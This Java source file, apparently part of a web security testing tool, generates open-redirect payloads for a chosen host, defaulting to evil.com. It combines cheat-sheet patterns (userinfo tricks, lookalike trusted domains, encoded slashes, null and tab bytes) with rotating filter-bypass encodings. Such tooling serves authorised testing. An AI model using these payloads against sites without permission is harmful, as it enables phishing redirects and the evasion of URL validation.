package ninja.ssrf.redirect;

import java.net.URI;
import java.net.URISyntaxException;
import java.net.URLEncoder;
import java.nio.charset.StandardCharsets;
import java.util.ArrayList;
import java.util.Collections;
import java.util.LinkedHashSet;
import java.util.List;
import java.util.Locale;
import java.util.Set;

/**
 * Builds open-redirect style payloads from a hostname (e.g. {@code evil.com}).
 * Includes common patterns from cheat sheets, protocol-relative URLs, slashes, and filter tricks.
 */
public final class OpenRedirectPayloads {

    /** Default absolute URL used when the user does not choose a custom domain. */
    public static final String DEFAULT_OPEN_REDIRECT_URL = "https://evil.com/";

    public static final String BYPASS_NONE = "None";
    public static final String BYPASS_ALL_ROTATE = "All bypasses (rotate per request)";
    public static final String BYPASS_URL_ENCODE = "URL-encode full payload";
    public static final String BYPASS_DOUBLE_SLASH_ENCODED = "Encode slashes as %2f%2f";
    public static final String BYPASS_DOUBLE_ENCODE = "Double-URL-encode payload";
    public static final String BYPASS_MIXED_CASE_SCHEME = "Mixed-case scheme (HtTp://)";
    public static final String BYPASS_TAB_NULL = "Tab / null between scheme and //";

    public static String[] bypassOptions() {
        return new String[] {
                BYPASS_NONE,
                BYPASS_ALL_ROTATE,
                BYPASS_URL_ENCODE,
                BYPASS_DOUBLE_SLASH_ENCODED,
                BYPASS_DOUBLE_ENCODE,
                BYPASS_MIXED_CASE_SCHEME,
                BYPASS_TAB_NULL
        };
    }

    private OpenRedirectPayloads() {}

    /**
     * Result of validating a custom {@code http(s)://} URL for open-redirect testing.
     */
    public static final class ParsedCustomHttpUrl {
        /** Host or {@code host:port} for host-centric payloads and canary matching. */
        public final String hostWithOptionalPort;
        /** Trimmed absolute URL as entered (path/query/fragment preserved). */
        public final String absoluteUrlTrimmed;

        public ParsedCustomHttpUrl(String hostWithOptionalPort, String absoluteUrlTrimmed) {
            this.hostWithOptionalPort = hostWithOptionalPort;
            this.absoluteUrlTrimmed = absoluteUrlTrimmed;
        }
    }

    /**
     * Validates a user-supplied absolute URL. Only {@code http} and {@code https}; host required.
     *
     * @return parsed host and original trimmed URL, or {@code null} if invalid
     */
    public static ParsedCustomHttpUrl parseCustomHttpHttpsUrl(String raw) {
        if (raw == null) {
            return null;
        }
        String t = raw.trim();
        if (t.isEmpty()) {
            return null;
        }
        try {
            URI uri = new URI(t);
            String scheme = uri.getScheme();
            if (scheme == null) {
                return null;
            }
            if (!scheme.equalsIgnoreCase("http") && !scheme.equalsIgnoreCase("https")) {
                return null;
            }
            String host = uri.getHost();
            if (host == null || host.isEmpty()) {
                return null;
            }
            int port = uri.getPort();
            String hostPort = port > 0 ? host + ":" + port : host;
            return new ParsedCustomHttpUrl(hostPort, t);
        } catch (URISyntaxException e) {
            return null;
        }
    }

    /**
     * Host (and optional port) from a user-supplied absolute URL for custom open-redirect mode.
     *
     * @return host or host:port for payloads and response matching, or {@code null} if invalid
     */
    public static String hostFromValidatedHttpHttpsUrl(String raw) {
        ParsedCustomHttpUrl p = parseCustomHttpHttpsUrl(raw);
        return p == null ? null : p.hostWithOptionalPort;
    }

    /**
     * Concrete bypass modes used when rotating \"All\" — also the set applied per payload in exhaustive custom scans.
     */
    public static String[] exhaustiveBypassModes() {
        return new String[] {
                BYPASS_NONE,
                BYPASS_URL_ENCODE,
                BYPASS_DOUBLE_SLASH_ENCODED,
                BYPASS_DOUBLE_ENCODE,
                BYPASS_MIXED_CASE_SCHEME,
                BYPASS_TAB_NULL
        };
    }

    /**
     * Extra redirect strings derived from the user's full URL (path/query), beyond host-only templates.
     */
    public static List<String> extraPayloadsFromAbsoluteUrl(String absoluteTrimmed) {
        if (absoluteTrimmed == null || absoluteTrimmed.trim().isEmpty()) {
            return Collections.emptyList();
        }
        String u = absoluteTrimmed.trim();
        List<String> out = new ArrayList<>();
        out.add(u);
        try {
            out.add(URLEncoder.encode(u, StandardCharsets.UTF_8.name()));
        } catch (Exception ignored) {
            // keep base list
        }
        if (u.regionMatches(true, 0, "https://", 0, 8)) {
            out.add("//" + u.substring(8));
        } else if (u.regionMatches(true, 0, "http://", 0, 7)) {
            out.add("//" + u.substring(7));
        }
        try {
            URI uri = new URI(u);
            String host = uri.getHost();
            if (host != null && !host.isEmpty()) {
                int port = uri.getPort();
                String auth = port > 0 ? host + ":" + port : host;
                String path = uri.getRawPath();
                if (path == null || path.isEmpty()) {
                    path = "/";
                }
                StringBuilder rel = new StringBuilder();
                rel.append("//").append(auth).append(path);
                if (uri.getRawQuery() != null) {
                    rel.append('?').append(uri.getRawQuery());
                }
                if (uri.getRawFragment() != null) {
                    rel.append('#').append(uri.getRawFragment());
                }
                String relStr = rel.toString();
                if (!out.contains(relStr)) {
                    out.add(relStr);
                }
            }
        } catch (URISyntaxException ignored) {
            // already validated when parsing custom URL
        }
        return dedupePreserveOrder(out);
    }

    public static List<String> mergePayloadListsDedupe(List<String> first, List<String> second) {
        LinkedHashSet<String> seen = new LinkedHashSet<>();
        List<String> out = new ArrayList<>();
        for (String s : first) {
            addIfNew(seen, out, s);
        }
        for (String s : second) {
            addIfNew(seen, out, s);
        }
        return out;
    }

    /**
     * Strip scheme/path; keep host[:port] for building payloads.
     */
    public static String normalizeHost(String input) {
        if (input == null) {
            return "";
        }
        String s = input.trim();
        if (s.isEmpty()) {
            return "";
        }
        if (s.contains("://")) {
            try {
                java.net.URL u = new java.net.URL(s);
                String h = u.getHost();
                if (h != null && !h.isEmpty()) {
                    int p = u.getPort();
                    return p > 0 ? h + ":" + p : h;
                }
            } catch (Exception ignored) {
                // fall through
            }
        }
        s = s.replaceFirst("^/+", "");
        int slash = s.indexOf('/');
        if (slash > 0) {
            s = s.substring(0, slash);
        }
        int q = s.indexOf('?');
        if (q > 0) {
            s = s.substring(0, q);
        }
        return s.trim();
    }

    /**
     * Base payloads (no extra encoding pass). Caller may add encoding variants.
     */
    public static List<String> basePayloads(String host) {
        String h = normalizeHost(host);
        List<String> out = new ArrayList<>();
        if (h.isEmpty()) {
            return out;
        }

        out.add("https://" + h);
        out.add("http://" + h);
        out.add("//" + h);
        out.add("///" + h);
        out.add("////" + h);
        out.add("//" + h + "/");
        out.add("https://" + h + "/");
        out.add("http://" + h + "/");
        out.add(h);
        out.add("https:" + h);
        out.add("http:" + h);
        out.add("https:/" + h);
        out.add("http:/" + h);
        out.add("\\/\\/" + h);
        out.add("/\\/" + h);
        out.add("//" + h + "%2f");
        out.add("//" + h + "%00");
        out.add("https://" + h + "?q=1");
        out.add("//" + h + "?next=/");
        out.add("https://" + h + "#");
        out.add("https://" + h + "%23");
        out.add("//" + h + "@");
        out.add("https://@" + h);
        out.add("https://" + h + ".");
        out.add("https://" + h + "%2e");
        out.add("https://trusted." + h);
        out.add("https://" + h + "/..");
        out.add("https://" + h + "/%2e%2e/");
        out.add("https://" + h + "%2f%2e%2e%2f");
        out.add("https:%2f%2f" + h);
        out.add("https://%2f%2f" + h);
        out.add("//" + h + "%00.www.google.com");
        out.add("////" + h + "//");
        out.add("https://" + h + "%09");
        out.add("https://" + h + "%0d%0a");
        out.add("/%09//" + h);
        out.add("https://" + h + "/%2f");
        out.add("https://" + h + "%252f");
        out.add("//" + h.toUpperCase(Locale.ROOT));
        out.add("HtTp://" + h);
        out.add("hTTps://" + h);
        out.add("https://" + h + "?redirect=https://" + h);
        out.add("//" + h + "\\");
        out.add("https://" + h + "\\@good.com");

        // More patterns from PayloadsAllTheThings — Open Redirect (filter bypass, path/query tricks):
        // https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Open%20Redirect/README.md
        if (h.contains(".")) {
            // Ideographic full stop instead of "." between labels (filter on ".")
            out.add("//" + h.replace(".", "%E3%80%82"));
            out.add("https://" + h.replace(".", "%E3%80%82") + "/");
            out.add("//" + h.replace('.', '\u3002'));
        }
        // www.whitelisted.com.evil.com style
        out.add("https://www.ibm.com." + h + "/");
        out.add("https://www.microsoft.com." + h + "/");
        // userinfo @ real host (RFC 1738 / browser URL parsing)
        out.add("https://www.facebook.com@" + h + "/");
        out.add("https://www.linkedin.com@" + h + "/");
        out.add("https://www.w3.org@" + h + "/");
        out.add("//user:pass@" + h + "/");
        // Nested absolute URL in path (path-based redirects)
        out.add("http://notused.invalid/http://" + h + "/");
        out.add("https://cdn.example/http://" + h + "/");
        out.add("https://www.google.com/redirect/http://" + h + "/");
        // Second URL introduced via ? (browser normalization quirks)
        out.add("?https://" + h + "/");
        out.add("?//" + h + "/");
        out.add("https://www.google.com?https://" + h + "/");
        // Folder segment resembling a host
        out.add("https://www.google.com/folder/" + h);
        out.add("https://www.google.com/folder/" + h + "/next");

        return dedupePreserveOrder(out);
    }

    /**
     * Adds URL-encoding and slash-encoding variants when {@code extraVariants} is true.
     */
    public static List<String> expand(String host, boolean extraVariants) {
        List<String> bases = basePayloads(host);
        if (!extraVariants) {
            return dedupePreserveOrder(bases);
        }
        Set<String> seen = new LinkedHashSet<>();
        List<String> all = new ArrayList<>();
        for (String b : bases) {
            addIfNew(seen, all, b);
            try {
                addIfNew(seen, all, URLEncoder.encode(b, StandardCharsets.UTF_8.name()));
            } catch (Exception ignored) {}
            addIfNew(seen, all, b.replace("//", "%2f%2f"));
            addIfNew(seen, all, b.replace(".", "%2e"));
            try {
                String once = URLEncoder.encode(b, StandardCharsets.UTF_8.name());
                addIfNew(seen, all, URLEncoder.encode(once, StandardCharsets.UTF_8.name()));
            } catch (Exception ignored) {}
        }
        return all;
    }

    /**
     * Apply selected bypass mode to a single payload (for rotation or single-shot).
     */
    public static String applyBypass(String payload, String mode, int rotateIndex) {
        if (payload == null || mode == null || BYPASS_NONE.equals(mode)) {
            return payload;
        }
        if (BYPASS_ALL_ROTATE.equals(mode)) {
            String[] modes = {
                    BYPASS_NONE,
                    BYPASS_URL_ENCODE,
                    BYPASS_DOUBLE_SLASH_ENCODED,
                    BYPASS_DOUBLE_ENCODE,
                    BYPASS_MIXED_CASE_SCHEME,
                    BYPASS_TAB_NULL
            };
            String m = modes[Math.floorMod(rotateIndex, modes.length)];
            return applyBypass(payload, m, 0);
        }
        try {
            switch (mode) {
                case BYPASS_URL_ENCODE:
                    return URLEncoder.encode(payload, StandardCharsets.UTF_8.name());
                case BYPASS_DOUBLE_SLASH_ENCODED:
                    return payload.replace("//", "%2f%2f");
                case BYPASS_DOUBLE_ENCODE:
                    return URLEncoder.encode(
                            URLEncoder.encode(payload, StandardCharsets.UTF_8.name()),
                            StandardCharsets.UTF_8.name());
                case BYPASS_MIXED_CASE_SCHEME:
                    if (payload.regionMatches(true, 0, "https://", 0, 8)) {
                        return "HtTp://" + payload.substring(8);
                    }
                    if (payload.regionMatches(true, 0, "http://", 0, 7)) {
                        return "HtTp://" + payload.substring(7);
                    }
                    return payload;
                case BYPASS_TAB_NULL:
                    if (payload.contains("//")) {
                        return payload.replaceFirst("//", "%09//");
                    }
                    return payload;
                default:
                    return payload;
            }
        } catch (Exception e) {
            return payload;
        }
    }

    private static void addIfNew(Set<String> seen, List<String> all, String s) {
        if (s == null || s.isEmpty()) {
            return;
        }
        if (seen.add(s)) {
            all.add(s);
        }
    }

    private static List<String> dedupePreserveOrder(List<String> in) {
        Set<String> seen = new LinkedHashSet<>();
        List<String> out = new ArrayList<>();
        for (String s : in) {
            addIfNew(seen, out, s);
        }
        return out;
    }
}
